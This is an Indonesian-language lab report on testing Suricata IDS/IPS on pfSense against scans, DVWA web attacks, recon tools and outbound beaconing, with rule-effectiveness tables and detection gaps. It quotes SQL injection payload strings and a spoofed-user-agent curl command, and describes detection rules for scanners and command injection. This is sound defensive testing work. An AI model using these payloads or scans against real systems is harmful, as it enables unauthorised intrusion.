Lab ini nguji Suricata di pfSense (LAN1/`em1`) sebagai NIDS sekaligus NIPS lewat 5 fase: deteksi scan (IDS), pemblokiran scan (IPS), serangan web DVWA (SQLi/XSS/Command Injection), web recon (Nikto/Gobuster/sqlmap), dan anomali outbound (exfiltration/DNS/C2 beacon). Device permanen di **Inline IPS Mode** sepanjang lab (bukan toggle IDS↔IPS per fase sesuai asumsi awal playbook) — keputusan sadar yang diambil di awal (lihat Preparation) supaya hasil jadi bukti *prevention* beneran, bukan cuma *detection*. Semua 5 Gate **PASSED**. Ruleset custom (`custom.rules`, 19 SID + 4 SID web-recon) berhasil ngeblok mayoritas skenario serangan terstruktur, dengan beberapa gap yang terdokumentasi jelas (bukan disembunyikan) buat iterasi lanjutan.

### Analisis — Rule yang Efektif

| Rule | Efektivitas | Catatan |
|---|---|---|
| `1000011` SYN scan | ✅ Efektif | `alert` base + `rate_filter` escalation ke `drop` pas volume tinggi (hping3 flood) — per-volume, bukan blanket block |
| `1000015` Nmap NSE UA | ✅ Efektif | Escalate ke `[Drop]` cepat (`rate_filter count:1/60s`) |
| `1000003` Command Injection | ✅ Efektif | Kedua separator (`;`,`\|`) ke-drop konsisten |
| `1000004` XSS Stored (POST) | ✅ Efektif (scope terbatas) | Cuma nyakup POST guestbook, GET gak ke-cover (lihat gap) |
| `1000017` SQLi (keyword-based) | ✅ Efektif (scope terbatas) | Nyangkut keyword SQL eksplisit, bukan boolean-based (lihat gap) |
| `1000101`/`1000104` UA Nikto/sqlmap | ✅ Efektif (sebagian) | sqlmap konsisten ke-drop; Nikto manual curl ke-drop tapi tool asli lolos (open question) |
| `1000102` High-rate 404 | ✅ Efektif | Fire konsisten di Nikto/Gobuster/EICAR 404 test |
| `1000103` Header fingerprint strange | ✅ Sangat efektif | Fire paling dominan & konsisten di semua scan/recon test |
| `1000005` Outbound GET drop | ✅ Efektif (scope sempit, by design) | Cuma match `http.method GET` — `HEAD`/`POST`/`PUT` lolos total (dibuktikan eksplisit di F5-01 & F5-03) |
| `1000008` Outbound non-web-port | ⚠️ Parsial | Alert-only (bukan drop), dan `threshold:type limit` bikin dia gak representatif buat ngukur volume/pola beaconing |
| `1000009`/`1000018`/`1000019` Pass (allowlist) | ✅ Efektif | Ketiganya lahir dari triase nyata (Wazuh, Ubuntu mirror, LimaCharlie EDR), bukan spekulatif |

**Temuan desain penting:** `$HTTP_PORTS` default gak nyakup port 443 — konsekuensinya semua traffic HTTPS keluar (termasuk yang normal) ke-anggep "non-web port" sama `1000008`, bikin rule itu noisy buat apapun yang encrypted. Dan mekanisme blocking Inline Mode ini **per-signature/per-volume** (lewat `rate_filter`), bukan toggle blanket "semua diblokir" — jadi tab **Blocks** (mekanisme Legacy full-IP-ban) gak relevan dipakai sebagai bukti, bukti valid selalu ada di **Alerts log** sebagai tag `[Drop]`.

### Rekomendasi (Konsolidasi Gap/PR Lanjutan)

1. **SQLi boolean-based** (`' OR '1'='1`, `' AND '1'='1`) — blind spot dikonfirmasi empiris, bahkan ET Open generic gak nangkep. Prioritas tertinggi buat rule baru.
2. **XSS Reflected (GET)** — custom rule `1000004` scope-nya POST doang (origin lab command-injection/guestbook). ET Open generic udah nutup sebagian (alert), tapi custom rule independen masih kosong.
3. **NULL scan (`1000012`) & Xmas scan (`1000013`)** — nihil total sepanjang histori log, root cause belum di-debug (apakah paket emang gak sampai ke Suricata, atau syntax `flags:0`/`flags:FPU` gak match).
4. **UA scanner generik** (masscan, dkk yang gak nge-spoof UA Nikto/sqlmap) — belum ada rule custom yang nyangkut.
5. **Nikto tool asli vs `curl -A "nikto"` manual** — discrepancy di `1000101`, root cause masih open question, butuh capture paket buat bandingin UA string asli.
6. **DNS DGA-like query anomaly** — gak ada rule (custom/ET Open) yang nyangkut pola subdomain random high-volume; cek status `emerging-dns.rules`.
7. **Rule beaconing (`1000008`)** — `threshold:type limit` kontraproduktif buat deteksi pola volume/interval beaconing; pertimbangkan `type both` atau rule terpisah khusus beaconing.

### Metrik Keberhasilan

| Metrik | Target | Aktual | Status |
|---|---|---|---|
| Fase 1: Alert scan muncul | ≥ 1 | Banyak (`1000011`,`1000015`+ET `2009358`,`1000103`) | ✅ |
| Fase 2: Scan diblokir | Ya | Single-port (F2-02) tidak — di bawah threshold volume; flood (F2-03) ✅ ke-drop 52.823/52.962 paket | ✅ (via volume test) |
| Fase 3: Alert SQLi/XSS muncul | ≥ 1 | Banyak (`1000017`,`1000104`,ET `2008538`,`1000004`,ET `2009714`) | ✅ |
| Fase 3: Serangan web diblokir (IPS) | Ya | SQLi (group by), XSS Stored, Command Injection, sqlmap — semua `[Drop]` | ✅ |
| Fase 4: Alert scanner muncul | ≥ 1 | Banyak (`1000101`,`1000102`,`1000103`,`1000104`,ET `2008538`) | ✅ |
| Fase 5: Alert outbound muncul | ≥ 1 | `1000005`,`1000008`,`1000102` | ✅ |
| Total alert terkumpul | — | Tidak dihitung agregat tunggal — log historis (dari 2026-07-17) tercampur lintas sesi, breakdown per-test ada di tiap section fase | — |
| Total block terkumpul | — | Idem, breakdown terbesar: F2-03 hping3 flood (52.823 paket `[Drop]`) | — |
